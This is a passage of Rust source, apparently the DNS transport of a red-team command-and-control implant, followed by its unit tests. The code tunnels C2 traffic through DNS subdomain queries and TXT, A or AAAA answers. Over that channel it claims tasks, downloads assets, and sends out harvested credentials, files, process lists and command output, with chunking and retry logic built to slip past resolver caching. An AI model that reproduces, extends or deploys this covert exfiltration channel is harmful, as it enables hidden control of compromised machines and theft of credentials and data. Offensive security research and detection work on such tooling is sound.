                host_port.to_string()
            } else {
                // Append default port
                format!("{}:53", host_port)
            }
        };
        let extra = crate::transport::extract_extra_from_config(&config);

        // Extract base_domain from extra field (required)
        let base_domain = extra
            .get("domain")
            .ok_or_else(|| anyhow::anyhow!("domain parameter is required in extra config"))?
            .to_string();

        if base_domain.is_empty() {
            return Err(anyhow::anyhow!("domain parameter cannot be empty"));
        }

        // Extract record_type from extra field (default: TXT)
        let record_type = extra
            .get("type")
            .map(|v| match v.to_lowercase().as_str() {
                "a" => DnsRecordType::A,
                "aaaa" => DnsRecordType::AAAA,
                _ => DnsRecordType::TXT,
            })
            .unwrap_or(DnsRecordType::TXT);

        let dns = DNS {
            base_domain: base_domain.clone(),
            dns_server: dns_server.clone(),
            record_type,
        };

        #[cfg(feature = "print_debug")]
        log::info!(
            "DNS transport initialized - server={}, domain={}, record_type={:?}",
            dns_server,
            base_domain,
            record_type
        );

        Ok(dns)
    }

    async fn claim_tasks(&mut self, request: ClaimTasksRequest) -> Result<ClaimTasksResponse> {
        self.dns_exchange(request, "/c2.C2/ClaimTasks").await
    }

    async fn fetch_asset(
        &mut self,
        request: FetchAssetRequest,
        sender: Sender<FetchAssetResponse>,
    ) -> Result<()> {
        // Send fetch request and get raw response bytes
        let response_bytes = self
            .dns_exchange_raw(
                Self::marshal_with_codec::<FetchAssetRequest, FetchAssetResponse>(request)?,
                "/c2.C2/FetchAsset",
            )
            .await?;

        // Parse length-prefixed encrypted chunks and send each one
        let mut offset = 0;
        while offset < response_bytes.len() {
            // Check if we have enough bytes for length prefix
            if offset + 4 > response_bytes.len() {
                break;
            }

            // Read 4-byte length prefix (big-endian)
            let chunk_len = u32::from_be_bytes([
                response_bytes[offset],
                response_bytes[offset + 1],
                response_bytes[offset + 2],
                response_bytes[offset + 3],
            ]) as usize;
            offset += 4;

            // Check if we have the full chunk
            if offset + chunk_len > response_bytes.len() {
                return Err(anyhow::anyhow!(
                    "Invalid chunk length: {} bytes at offset {}, total size {}",
                    chunk_len,
                    offset - 4,
                    response_bytes.len()
                ));
            }

            // Extract and decrypt chunk
            let encrypted_chunk = &response_bytes[offset..offset + chunk_len];
            let chunk_response = Self::unmarshal_with_codec::<FetchAssetRequest, FetchAssetResponse>(
                encrypted_chunk,
            )?;

            // Send chunk through channel
            sender
                .send(chunk_response)
                .map_err(|_| anyhow::anyhow!("receiver dropped"))
                .context("failed to send chunk")?;

            offset += chunk_len;
        }

        Ok(())
    }

    async fn report_credential(
        &mut self,
        request: ReportCredentialRequest,
    ) -> Result<ReportCredentialResponse> {
        self.dns_exchange(request, "/c2.C2/ReportCredential").await
    }

    async fn report_file(
        &mut self,
        request: Receiver<ReportFileRequest>,
    ) -> Result<ReportFileResponse> {
        // Spawn a task to collect chunks from the sync channel receiver
        // This is necessary because iterating over the sync receiver would block the async task
        let handle = tokio::spawn(async move {
            let mut all_chunks = Vec::new();

            for chunk in request {
                let chunk_bytes =
                    Self::marshal_with_codec::<ReportFileRequest, ReportFileResponse>(chunk)?;
                // Prefix each chunk with its length (4 bytes, big-endian)
                all_chunks.extend_from_slice(&(chunk_bytes.len() as u32).to_be_bytes());
                all_chunks.extend_from_slice(&chunk_bytes);
            }

            Ok::<Vec<u8>, anyhow::Error>(all_chunks)
        });

        // Wait for the spawned task to complete
        let all_chunks = handle
            .await
            .context("failed to join chunk collection task")??;

        if all_chunks.is_empty() {
            return Err(anyhow::anyhow!("No file data provided"));
        }

        // Send all chunks as a single DNS exchange
        let response_bytes = self
            .dns_exchange_raw(all_chunks, "/c2.C2/ReportFile")
            .await?;

        // Unmarshal response
        Self::unmarshal_with_codec::<ReportFileRequest, ReportFileResponse>(&response_bytes)
    }

    async fn report_process_list(
        &mut self,
        request: ReportProcessListRequest,
    ) -> Result<ReportProcessListResponse> {
        self.dns_exchange(request, "/c2.C2/ReportProcessList").await
    }

    async fn report_output(
        &mut self,
        request: ReportOutputRequest,
    ) -> Result<ReportOutputResponse> {
        self.dns_exchange(request, "/c2.C2/ReportOutput").await
    }

    fn get_type(&mut self) -> pb::c2::transport::Type {
        pb::c2::transport::Type::TransportDns
    }

    async fn create_portal(
        &mut self,
        _rx: tokio::sync::mpsc::Receiver<CreatePortalRequest>,
        _tx: tokio::sync::mpsc::Sender<CreatePortalResponse>,
    ) -> Result<()> {
        Err(anyhow::anyhow!(
            "create_portal not supported over DNS transport"
        ))
    }

    fn is_active(&self) -> bool {
        !self.base_domain.is_empty() && !self.dns_server.is_empty()
    }

    fn name(&self) -> &'static str {
        "dns"
    }

    async fn forward_raw(
        &mut self,
        _path: String,
        _rx: tokio::sync::mpsc::Receiver<Vec<u8>>,
        _tx: tokio::sync::mpsc::Sender<Vec<u8>>,
    ) -> anyhow::Result<()> {
        Err(anyhow::anyhow!(
            "DNS transport does not support raw forwarding"
        ))
    }

    fn list_available(&self) -> Vec<String> {
        vec!["dns".to_string()]
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::TransportType;
    use pb::conv::PacketType;

    // ============================================================
    // CRC32 Tests
    // ============================================================

    #[test]
    fn test_crc32_basic() {
        let data = b"test data for CRC validation";
        let crc = conv::calculate_crc32(data);

        // Verify same data produces same CRC
        let crc2 = conv::calculate_crc32(data);
        assert_eq!(crc, crc2);

        // Verify different data produces different CRC
        let crc3 = conv::calculate_crc32(b"test datA for CRC validation");
        assert_ne!(crc, crc3);
    }

    #[test]
    fn test_crc32_known_value() {
        // CRC32 IEEE of "123456789" is 0xCBF43926
        let data = b"123456789";
        let crc = conv::calculate_crc32(data);
        assert_eq!(crc, 0xCBF43926);
    }

    #[test]
    fn test_generate_conv_id_length() {
        let conv_id = conv::generate_conv_id();
        assert_eq!(conv_id.len(), conv::CONV_ID_LENGTH);
    }

    #[test]
    fn test_generate_conv_id_charset() {
        let conv_id = conv::generate_conv_id();
        for c in conv_id.chars() {
            assert!(c.is_ascii_lowercase() || c.is_ascii_digit());
        }
    }

    #[test]
    fn test_generate_conv_id_uniqueness() {
        let id1 = conv::generate_conv_id();
        let id2 = conv::generate_conv_id();
        // Statistically, two random 8-char IDs should not be equal
        assert_ne!(id1, id2);
    }

    #[test]
    fn test_encode_data_lowercase() {
        let data = b"hello";
        let encoded = DNS::encode_data(data);

        // Should be lowercase
        assert_eq!(encoded, encoded.to_lowercase());
    }

    #[test]
    fn test_encode_data_valid_chars() {
        let data = b"test data with various bytes \x00\xFF";
        let encoded = DNS::encode_data(data);

        // Base32 only uses a-z, 2-7
        for c in encoded.chars() {
            assert!(
                c.is_ascii_lowercase() || ('2'..='7').contains(&c),
                "Invalid char in base32: {}",
                c
            );
        }
    }

    // ============================================================
    // URL Parsing / Transport::new Tests
    // ============================================================

    // Helper function to create a test config with DNS URI and extra params
    fn create_dns_test_config(uri: &str, extra: &str) -> Config {
        use pb::c2::{AvailableTransports, Beacon, Transport};
        Config {
            info: Some(Beacon {
                available_transports: Some(AvailableTransports {
                    transports: vec![Transport {
                        uri: uri.to_string(),
                        interval: 5,
                        r#type: TransportType::TransportDns as i32,
                        extra: extra.to_string(),
                        jitter: 0.0,
                    }],
                    active_index: 0,
                }),
                ..Default::default()
            }),
            ..Default::default()
        }
    }

    #[test]
    fn test_new_single_server() {
        let config = create_dns_test_config("dns://8.8.8.8:53", r#"{"domain": "dnsc2.realm.pub"}"#);
        let dns = DNS::new(config).expect("should parse");

        assert_eq!(dns.base_domain, "dnsc2.realm.pub");
        assert_eq!(dns.dns_server, "8.8.8.8:53");
        assert_eq!(dns.record_type, DnsRecordType::TXT);
    }

    #[test]
    fn test_new_record_type_a() {
        let config = create_dns_test_config(
            "dns://8.8.8.8:53",
            r#"{"domain": "dnsc2.realm.pub", "type": "a"}"#,
        );
        let dns = DNS::new(config).expect("should parse");
        assert_eq!(dns.record_type, DnsRecordType::A);
    }

    #[test]
    fn test_new_record_type_aaaa() {
        let config = create_dns_test_config(
            "dns://8.8.8.8:53",
            r#"{"domain": "dnsc2.realm.pub", "type": "aaaa"}"#,
        );
        let dns = DNS::new(config).expect("should parse");
        assert_eq!(dns.record_type, DnsRecordType::AAAA);
    }

    #[test]
    fn test_new_record_type_txt_default() {
        let config = create_dns_test_config("dns://8.8.8.8:53", r#"{"domain": "dnsc2.realm.pub"}"#);
        let dns = DNS::new(config).expect("should parse");
        assert_eq!(dns.record_type, DnsRecordType::TXT);
    }

    #[test]
    fn test_new_missing_domain() {
        let config = create_dns_test_config("dns://8.8.8.8:53", "{}");
        let result = DNS::new(config);
        assert!(result.is_err());
        assert!(result
            .unwrap_err()
            .to_string()
            .contains("domain parameter is required"));
    }

    // ============================================================
    // DNS Packet Building Tests
    // ============================================================

    #[test]
    fn test_build_subdomain_simple() {
        let dns = DNS {
            base_domain: "dnsc2.realm.pub".to_string(),
            dns_server: "dns://8.8.8.8:53".to_string(),
            record_type: DnsRecordType::TXT,
        };

        let packet = ConvPacket {
            r#type: PacketType::Init as i32,
            sequence: 0,
            conversation_id: "test1234".to_string(),
            data: vec![0x01, 0x02],
            crc32: 0,
            acks: vec![],
            nacks: vec![],
        };

        let subdomain = dns.build_subdomain(&packet).expect("should build");

        // Should end with base domain
        assert!(subdomain.ends_with(".dnsc2.realm.pub"));

        // Should not exceed DNS limits
        assert!(subdomain.len() <= MAX_DNS_NAME_LENGTH);

        // Each label should be <= 63 chars
        for label in subdomain.split('.') {
            assert!(
                label.len() <= MAX_LABEL_LENGTH,
                "Label too long: {}",
                label.len()
            );
        }
    }

    #[test]
    fn test_build_subdomain_label_splitting() {
        let dns = DNS {
            base_domain: "x.com".to_string(),
            dns_server: "dns://8.8.8.8:53".to_string(),
            record_type: DnsRecordType::TXT,
        };

        // Create a packet with enough data to require label splitting
        let packet = ConvPacket {
            r#type: PacketType::Data as i32,
            sequence: 1,
            conversation_id: "test1234".to_string(),
            data: vec![0xAA; 50], // 50 bytes of data
            crc32: conv::calculate_crc32(&[0xAA; 50]),
            acks: vec![],
            nacks: vec![],
        };

        let subdomain = dns.build_subdomain(&packet).expect("should build");

        // Should have multiple labels (dots)
        let label_count = subdomain.matches('.').count();
        assert!(
            label_count > 1,
            "Expected multiple labels, got {}",
            label_count
        );
    }

    // ============================================================
    // DNS Query Building Tests
    // ============================================================

    #[test]
    fn test_build_dns_query_txt() {
        let dns = DNS {
            base_domain: "dnsc2.realm.pub".to_string(),
            dns_server: String::new(),
            record_type: DnsRecordType::TXT,
        };

        let (query, txid) = dns
            .build_dns_query("test.dnsc2.realm.pub")
            .expect("should build");

        // Header should be 12 bytes minimum
        assert!(query.len() > 12);

        // Transaction ID should be in first 2 bytes
        let query_txid = u16::from_be_bytes([query[0], query[1]]);
        assert_eq!(query_txid, txid);

        // Flags should be standard query (0x0100)
        assert_eq!(query[2], 0x01);
        assert_eq!(query[3], 0x00);

        // Questions count should be 1
        assert_eq!(query[4], 0x00);
        assert_eq!(query[5], 0x01);
    }

    // ============================================================
    // DNS Response Parsing Tests
    // ============================================================

    #[test]
    fn test_parse_dns_response_too_short() {
        let dns = DNS {
            base_domain: String::new(),
            dns_server: String::new(),
            record_type: DnsRecordType::TXT,
        };

        let short_response = vec![0u8; 10]; // Less than 12 bytes
        let result = dns.parse_dns_response(&short_response, 0x1234);
        assert!(result.is_err());
    }

    #[test]
    fn test_parse_dns_response_txid_mismatch() {
        let dns = DNS {
            base_domain: String::new(),
            dns_server: String::new(),
            record_type: DnsRecordType::TXT,
        };

        // Response with different transaction ID
        let mut response = vec![0u8; 20];
        response[0] = 0x12;
        response[1] = 0x34; // txid = 0x1234

        let result = dns.parse_dns_response(&response, 0x5678); // Expect 0x5678
        assert!(result.is_err());
        assert!(result.unwrap_err().to_string().contains("mismatch"));
    }

    /// Build a DNS response message for a TXT query with a single answer.
    ///
    /// Mirrors the wire format emitted by tavern's DNS redirector
    /// (tavern/internal/redirectors/dns/dns.go sendDNSResponse).
    ///
    /// The answer owner name may be emitted as a 2-byte compression pointer
    /// (what tavern sends) or as a full expanded name (how some recursive
    /// resolvers re-encode the response before returning it to the client).
    fn build_dns_response(packet_data: &[u8], expand_answer_name: bool) -> Vec<u8> {
        let question_name = "baarcubspbzxez3yozucehqkcexwgmroimzc6q3mmfuw2vdbonvxgeaddcanz6g.mbuqjaaq.ad.cms-azure.com";
        let txid: u16 = 0x1234;

        let mut response = Vec::new();

        // Header: ID, flags (0x8180 = response, RD+RA), QDCOUNT=1, ANCOUNT=1
        response.extend_from_slice(&txid.to_be_bytes());
        response.extend_from_slice(&[0x81, 0x80]);
        response.extend_from_slice(&[0x00, 0x01]); // QDCOUNT
        response.extend_from_slice(&[0x00, 0x01]); // ANCOUNT
        response.extend_from_slice(&[0x00, 0x00]); // NSCOUNT
        response.extend_from_slice(&[0x00, 0x00]); // ARCOUNT

        // Question: QNAME, QTYPE=TXT(16), QCLASS=IN(1)
        for label in question_name.split('.') {
            response.push(label.len() as u8);
            response.extend_from_slice(label.as_bytes());
        }
        response.push(0x00); // Root label
        response.extend_from_slice(&[0x00, 0x10]); // QTYPE: TXT
        response.extend_from_slice(&[0x00, 0x01]); // QCLASS: IN

        // Answer owner name
        if expand_answer_name {
            // Full expanded name (how some resolvers re-encode the answer)
            for label in question_name.split('.') {
                response.push(label.len() as u8);
                response.extend_from_slice(label.as_bytes());
            }
            response.push(0x00); // Root label
        } else {
            // Compression pointer to the question qname (0xC00C)
            response.extend_from_slice(&[0xC0, 0x0C]);
        }

        // TYPE=TXT(16), CLASS=IN(1), TTL=60, RDLENGTH, RDATA
        response.extend_from_slice(&[0x00, 0x10]); // TYPE: TXT
        response.extend_from_slice(&[0x00, 0x01]); // CLASS: IN
        response.extend_from_slice(&[0x00, 0x00, 0x00, 0x3c]); // TTL: 60

        // TXT RDATA: `<len><bytes>` chunk(s)
        let mut rdata = Vec::new();
        let mut remaining = packet_data;
        while !remaining.is_empty() {
            let chunk_len = remaining.len().min(255);
            rdata.push(chunk_len as u8);
            rdata.extend_from_slice(&remaining[..chunk_len]);
            remaining = &remaining[chunk_len..];
        }
        if rdata.is_empty() {
            rdata.push(0x00);
        }
        response.extend_from_slice(&(rdata.len() as u16).to_be_bytes());
        response.extend_from_slice(&rdata);

        response
    }

    #[test]
    fn test_parse_dns_response_pointer_name() {
        // Regression: a response with the answer owner name as a compression
        // pointer (what tavern's redirector emits) must parse.
        let dns = DNS {
            base_domain: String::new(),
            dns_server: String::new(),
            record_type: DnsRecordType::TXT,
        };

        let status_bytes = vec![
            0x08, 0x04, 0x1a, 0x08, 0x32, 0x78, 0x73, 0x72, 0x67, 0x78, 0x76, 0x68,
        ];
        let response = build_dns_response(&status_bytes, false);

        let result = dns.parse_dns_response(&response, 0x1234);
        assert_eq!(result.unwrap(), status_bytes);
    }

    #[test]
    fn test_parse_dns_response_expanded_name() {
        // Regression: some recursive resolvers re-encode the answer owner
        // name as a full expanded name instead of a compression pointer.
        // The parser must not misread the record and fail with
        // "Invalid DNS record length".
        let dns = DNS {
            base_domain: String::new(),
            dns_server: String::new(),
            record_type: DnsRecordType::TXT,
        };

        let status_bytes = vec![
            0x08, 0x04, 0x1a, 0x08, 0x32, 0x78, 0x73, 0x72, 0x67, 0x78, 0x76, 0x68,
        ];
        let response = build_dns_response(&status_bytes, true);

        let result = dns.parse_dns_response(&response, 0x1234);
        assert_eq!(result.unwrap(), status_bytes);
    }

    #[test]
    fn test_fetch_should_retry_empty_response() {
        // Regression: the redirector returns an EMPTY TXT answer while its
        // upstream gRPC call is still in flight ("response not ready yet - upstream
        // call in progress"). The agent must retry the FETCH instead of failing the
        // whole exchange; only give up once the attempt budget is exhausted.
        assert!(DNS::fetch_should_retry(0)); // First empty response: retry.
        assert!(DNS::fetch_should_retry(conv::FETCH_MAX_ATTEMPTS - 2));
        assert!(!DNS::fetch_should_retry(conv::FETCH_MAX_ATTEMPTS - 1)); // Last attempt: give up.
        assert!(!DNS::fetch_should_retry(conv::FETCH_MAX_ATTEMPTS));
    }

    #[test]
    fn test_fetch_empty_response_error_message() {
        // The exhaustion error should be explicit about the retry budget so the
        // operator can distinguish an in-flight upstream from a hard failure.
        let err = anyhow::anyhow!(
            "Server returned empty response after {} FETCH attempts.",
            conv::FETCH_MAX_ATTEMPTS
        );
        let msg = err.to_string();
        assert!(msg.starts_with("Server returned empty response after"));
        assert!(msg.contains(&conv::FETCH_MAX_ATTEMPTS.to_string()));
    }

    #[test]
    fn test_fetch_sequence_distinct_per_attempt() {
        // Regression: each FETCH retry must encode a DIFFERENT QNAME so recursive
        // resolvers don't re-serve the cached empty "in progress" answer (TTL 60)
        // instead of forwarding the retry to the redirector. The `sequence` field
        // varies per attempt (the server ignores `sequence`, so this is wire-safe).
        let base = 3usize; // total_chunks
        let seq0 = DNS::fetch_sequence(base, 0);
        let seq1 = DNS::fetch_sequence(base, 1);
        let seq9 = DNS::fetch_sequence(base, conv::FETCH_MAX_ATTEMPTS - 1);
        assert_ne!(seq0, seq1);
        assert_ne!(seq0, seq9);
        // Base sequence is still total_chunks+1 on the first attempt.
        assert_eq!(seq0, (base + 1) as u32);
        assert_eq!(seq9, (base + conv::FETCH_MAX_ATTEMPTS) as u32);
    }

    // ============================================================
    // Chunk Size Calculation Tests
    // ============================================================

    #[test]
    fn test_calculate_max_chunk_size_larger_domain_smaller_chunk() {
        let dns_short = DNS {
            base_domain: "x.co".to_string(),
            dns_server: String::new(),
            record_type: DnsRecordType::TXT,
        };

        let dns_long = DNS {
            base_domain: "very.long.subdomain.dnsc2.realm.pub".to_string(),
            dns_server: String::new(),
            record_type: DnsRecordType::TXT,
        };

        let chunk_short = dns_short.calculate_max_chunk_size(10);
        let chunk_long = dns_long.calculate_max_chunk_size(10);

        // Longer domain leaves less room for data (or same if both exceed available space)
        assert!(chunk_short >= chunk_long);
    }

    // ============================================================
    // Validate and Prepare Chunks Tests
    // ============================================================

    #[test]
    fn test_validate_and_prepare_chunks_empty() {
        let dns = DNS {
            base_domain: "dnsc2.realm.pub".to_string(),
            dns_server: String::new(),
            record_type: DnsRecordType::TXT,
        };

        let (chunk_size, total_chunks, crc) = dns.validate_and_prepare_chunks(&[]).unwrap();

        assert!(chunk_size > 0);
        assert_eq!(total_chunks, 1); // Even empty data needs 1 chunk
                                     // CRC is deterministic - just verify it's calculated
        assert_eq!(crc, conv::calculate_crc32(&[]));
    }

    #[test]
    fn test_validate_and_prepare_chunks_small_data() {
        let dns = DNS {
            base_domain: "dnsc2.realm.pub".to_string(),
            dns_server: String::new(),
            record_type: DnsRecordType::TXT,
        };

        let data = vec![0xAA; 50];
        let (chunk_size, total_chunks, crc) = dns.validate_and_prepare_chunks(&data).unwrap();

        assert!(chunk_size > 0);
        assert!(total_chunks >= 1);
        assert_eq!(crc, conv::calculate_crc32(&data));
    }

    #[test]
    fn test_validate_and_prepare_chunks_exceeds_max() {
        let dns = DNS {
            base_domain: "dnsc2.realm.pub".to_string(),
            dns_server: String::new(),
            record_type: DnsRecordType::TXT,
        };

        let huge_data = vec![0xFF; MAX_DATA_SIZE + 1];
        let result = dns.validate_and_prepare_chunks(&huge_data);

        assert!(result.is_err());
        assert!(result.unwrap_err().to_string().contains("exceeds maximum"));
    }

    // ============================================================
    // Transport Trait Tests
    // ============================================================

    #[test]
    fn test_init_creates_empty_transport() {
        let dns = DNS::init();
        assert!(dns.base_domain.is_empty());
        assert!(dns.dns_server.is_empty());
        assert!(!dns.is_active());
    }

    #[test]
    fn test_is_active_with_config() {
        let dns = DNS {
            base_domain: "dnsc2.realm.pub".to_string(),
            dns_server: "dns://8.8.8.8:53".to_string(),
            record_type: DnsRecordType::TXT,
        };

        assert!(dns.is_active());
    }

    #[test]
    fn test_is_active_empty_domain() {
        let dns = DNS {
            base_domain: String::new(),
            dns_server: "dns://8.8.8.8:53".to_string(),
            record_type: DnsRecordType::TXT,
        };

        assert!(!dns.is_active());
    }

    #[test]
    fn test_is_active_no_server() {
        let dns = DNS {
            base_domain: "dnsc2.realm.pub".to_string(),
            dns_server: String::new(),
            record_type: DnsRecordType::TXT,
        };

        assert!(!dns.is_active());
    }

    #[test]
    fn test_name_returns_dns() {
        let dns = DNS::init();
        assert_eq!(dns.name(), "dns");
    }

    #[test]
    fn test_list_available() {
        let dns = DNS::init();
        let available = dns.list_available();
        assert_eq!(available, vec!["dns".to_string()]);
    }

    #[test]
    fn test_get_type() {
        let mut dns = DNS::init();
        assert_eq!(dns.get_type(), pb::c2::transport::Type::TransportDns);
    }

    // ============================================================
    // DnsRecordType Tests
    // ============================================================

    #[test]
    fn test_dns_record_type_equality() {
        assert_eq!(DnsRecordType::TXT, DnsRecordType::TXT);
        assert_eq!(DnsRecordType::A, DnsRecordType::A);
        assert_eq!(DnsRecordType::AAAA, DnsRecordType::AAAA);
        assert_ne!(DnsRecordType::TXT, DnsRecordType::A);
    }

    // ============================================================
    // Chunk Response Processing Tests
    // ============================================================

    #[test]
    fn test_process_chunk_response_invalid_protobuf() {
        let invalid_data = vec![0xFF, 0xFF, 0xFF];
        let result = DNS::process_chunk_response(&invalid_data, 1, 10);

        // Should not error, just mark for retry
        assert!(result.is_ok());
        let (_acks, nacks) = result.unwrap();
        assert!(nacks.contains(&1));
    }

    #[test]
    fn test_process_chunk_response_valid_status() {
        // Create a valid STATUS packet with ACKs
        let status_packet = ConvPacket {
            r#type: PacketType::Status as i32,
            sequence: 0,
            conversation_id: "test".to_string(),
            data: vec![],
            crc32: 0,
            acks: vec![AckRange {
                start_seq: 1,
                end_seq: 3,
            }],
            nacks: vec![5, 6],
        };

        let mut buf = Vec::new();
        status_packet.encode(&mut buf).unwrap();

        let result = DNS::process_chunk_response(&buf, 1, 10);
        assert!(result.is_ok());

        let (acks, nacks) = result.unwrap();
        assert!(acks.contains(&1));
        assert!(acks.contains(&2));
        assert!(acks.contains(&3));
        assert!(nacks.contains(&5));
        assert!(nacks.contains(&6));
    }
}
